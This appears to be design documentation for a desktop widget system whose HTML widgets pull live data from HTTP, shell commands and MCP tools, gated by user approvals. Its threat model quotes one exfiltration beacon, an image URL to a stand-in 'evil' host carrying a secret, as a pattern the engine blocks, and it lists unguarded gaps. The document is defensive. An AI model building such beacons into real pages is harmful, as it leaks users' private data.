# Live data: declarative widgets

A widget made in chat is one HTML document. To keep it live without anyone
writing TypeScript, the document says where its data comes from
(`<ow-data>`) and where each value goes (`{{…}}` placeholders). widgetd loads
the data on the widget's `refresh` schedule and rebuilds the IR, so the
widget on the desktop (companion app, WidgetKit, Raycast) stays current.

```html
<ow-widget title="Next meetings" size="medium" refresh="300">
  <ow-data name="events" source="mcp" server="calendar" tool="list_events" args='{"max":3}' select="items"
           sample='[{"title":"Standup","start":"2026-12-15T09:30:00Z","url":"https://cal.example.com/1"}]'></ow-data>
  <ow-data name="wx" source="http" select="current" sample='{"temperature_2m": 18}'
           url="https://api.open-meteo.com/v1/forecast?latitude=52.5&longitude=13.4&current=temperature_2m"></ow-data>
  <ow-data name="up" source="shell" command="uptime"></ow-data>
  <h2>{{wx.temperature_2m | number:0}}°</h2>
  <ul><li data-each="events" data-limit="3" data-href="{{url}}">{{title}}<small>{{start | time}}</small></li></ul>
  <small data-if="!events" data-tone="muted">Nothing scheduled</small>
</ow-widget>
```

The code: `packages/core/src/Template.ts` (template engine),
`packages/core/src/Declarative.ts` (specs, loading, the `WidgetSource`),
`packages/daemon/src/{McpServers,Approvals,Library}.ts` (MCP client,
approvals, saved widgets).

## Sources: `<ow-data>`

Each `<ow-data>` is decoded from its attributes with an Effect Schema
(`Declarative.DataSpec`). Elements that don't decode are ignored and reported
(`create_widget` turns them into warnings); while an agent is still writing,
an unfinished tag simply isn't there yet, so streaming never runs half a spec.

| Attribute | For | Meaning |
|---|---|---|
| `name` | all | What templates call it: letters, digits, `_`; unique per widget |
| `source` | all | `http`, `shell` or `mcp` |
| `url` | http | `http://` or `https://`; fetched with GET |
| `command` | shell | Run with `/bin/sh -c` |
| `server`, `tool`, `args` | mcp | A server name from `<dataDir>/mcp.json`, the tool, and its arguments as a JSON object |
| `select` | all | Dot path into the result (`items`, `data.0.current`); default: all of it |
| `timeout` | all | Seconds, 1–120; default 10 |
| `sample` | all | JSON shaped like the *selected* value; previews and galleries render it |

Results become JSON: an HTTP body or a command's stdout is parsed as JSON
when it is JSON, else kept as text (trimmed, at most 1 MB). An MCP tool result
is its `structuredContent`, else its text content parsed as JSON, else the
text; `isError` results count as failures.

Sources load concurrently, each with its timeout. A source that fails or
times out leaves its name empty (the rest still render), and
`{{$status.name}}` says `ok`, `error` or `needs-approval`. Only when *every*
source that ran failed does the load fail; widgetd then keeps the last good
output, like any other widget.

`refresh` on `<ow-widget>` is the seconds between loads: at least 15, and 300
when a widget with data doesn't say.

## Templates

Templates are applied to the parsed document (htmlparser2), not to strings,
and the result is serialized and read by the ordinary [dialect](html-dialect.md).

| Syntax | Meaning |
|---|---|
| `{{path}}` | The value at `path` (`wx.current.temp`, `items.0.title`), as text |
| `{{path \| fmt \| fmt:arg}}` | Formatters, left to right; quote args that contain `\|` or `:` |
| `data-each="path"` | Repeat the element once per array item; inside, paths look in the item first, then outwards; `this` is the item and `@index` its position |
| `data-limit="n"` | With `data-each`: at most `n` items |
| `data-if="path"`, `data-if="!path"` | Keep the element only if the value is truthy / falsy (empty arrays, empty strings, 0, `false`, null are falsy) |
| `$now`, `$status.name` | The load time (ms) and each source's state |

Formatters (pure; dates take ISO strings, epoch milliseconds, or epoch
seconds below 10¹¹):

| Formatter | Example |
|---|---|
| `time` | `9:30 AM` |
| `date` | `Dec 15` |
| `datetime` | `Dec 15 at 9:30 AM` |
| `relative` | `in 5 min.`, `3 hr. ago`, `tomorrow` (from the load time) |
| `number`, `number:1` | `1,234.57`, `3.0` |
| `percent`, `percent:1` | `0.4234` → `42%`, `42.3%` |
| `upper`, `lower` | |
| `length` | items in an array, characters in a string |
| `truncate:20` | cuts with `…` |
| `default:"n/a"` | when the value is missing or empty |

Unknown formatters pass the value through (and `create_widget` warns). A
missing path renders as empty text and a `data-each` over something that
isn't an array repeats zero times: templates never throw. An unterminated
`{{…` at the end of a streaming document renders as nothing.

Times use the host's time zone and `en-US`.

## Permissions

| Source | Runs |
|---|---|
| `http` | always (GET only) |
| `shell` | only after the user approves it |
| `mcp` | only after the user approves it |

An approval is for an exact spec: the SHA-256 of what runs — the command, or
the server, tool and arguments (`Declarative.specKey`). Change any of those
and it needs approving again; renaming the source or changing `select`,
`timeout` or `sample` doesn't. The same spec approved for one widget is
approved for all.

```
<dataDir>/approvals.json   { "approvals": { "<sha256>": { "source", "summary", "approvedAt", "widget" } } }
<dataDir>/pending.json     { "updatedAt", "pending": [{ "instance", "widget", "title", "name", "source", "summary", "hash" }] }
```

- Unapproved sources never run. The widget shows a **Needs approval** state
  instead of its template: a warning badge, one line per waiting source
  (`shell: uptime`, `MCP calendar → list_events({"max":3})`) and the
  approve command.
- widgetd rewrites `pending.json` on every reconcile so hosts can show the
  requests. It reconciles when `approvals.json` changes, so approving takes
  effect within a moment.
- The user approves with the daemon CLI (or a host UI that writes
  `approvals.json`):

  ```sh
  bun packages/daemon/src/main.ts list-pending
  bun packages/daemon/src/main.ts approve <instance or widget id>
  bun packages/daemon/src/main.ts revoke <instance or widget id>
  ```
- The MCP server can *read* approvals (`approval_status`, and to tell the
  agent what to ask for) but has no way to write them.
- A missing or corrupt `approvals.json` approves nothing.

## MCP servers: `<dataDir>/mcp.json`

`mcp` sources call servers listed in `<dataDir>/mcp.json`, in Claude Desktop's
`mcpServers` shape. You can copy entries from `claude_desktop_config.json`;
omniwidget never reads or changes your Claude config itself.

```json
{
  "mcpServers": {
    "calendar": { "command": "npx", "args": ["-y", "some-calendar-mcp"], "env": { "TOKEN": "…" } },
    "remote": { "url": "https://example.com/mcp", "headers": { "Authorization": "Bearer …" } }
  }
}
```

The client is Effect's own (`effect/ai/McpClient`), so there's no extra MCP
SDK: stdio servers are spawned with the platform's `ChildProcessSpawner`
(`env` is added to the inherited environment), URL servers use the
Streamable HTTP transport. It offers protocol 2025-11-25 and falls back to
2025-06-18 and 2025-03-26 when a server doesn't support it. Connections are
shared per server and closed after two idle minutes; editing a server's entry
gives it a fresh connection. The file is read on every call, so there is
nothing to restart.

## Threat model

Widgets are written by an agent, and data comes from the network, commands
and other MCP servers. What we defend against, and how:

- **An agent-written widget runs commands or reads private tools.** `shell`
  and `mcp` sources need the user's approval of the exact command or call;
  the agent can see what's pending but can't approve. Changing the spec
  revokes it in effect. Built-in TypeScript widgets aren't gated: they are
  code in this repository.
- **Fetched data injects markup or script.** It can't: every `{{…}}` is
  escaped by the serializer, there is no raw output, and data rendered by a
  template is never evaluated as a template again. `<script>` and `<style>`
  contents are never interpolated.
- **Fetched data changes what a click does.** `data-run` (commands), `style`
  and `on*` attributes never take data; such attributes are dropped. URL
  attributes (`href`, `data-href`, `src`) take a whole value that must be
  http(s) (or `mailto:` for links), so data can't produce a `javascript:` or
  `file:` link. `data-prompt` can take data; clicking it sends that text to
  the agent as the user, so treat such buttons like any link.
- **A widget leaks approved data to someone else.** A template can't splice
  data into a URL (`src="https://evil/?q={{secret}}"` is dropped), so it
  can't build a beacon from an approved command's output. `http` specs are
  static: their URL never contains data.
- **Not covered.** `http` GETs need no approval, so a widget can fetch any
  URL the machine can reach, including local services (the response is only
  displayed, and returned to the agent in the first-load preview). An
  approved command runs with the user's rights every refresh. Approvals are a
  local file, so anything that can write to the data dir can approve. Raw
  `Html` nodes (`<svg>`, custom elements) are drawn by web views as the agent
  wrote them, data or not.
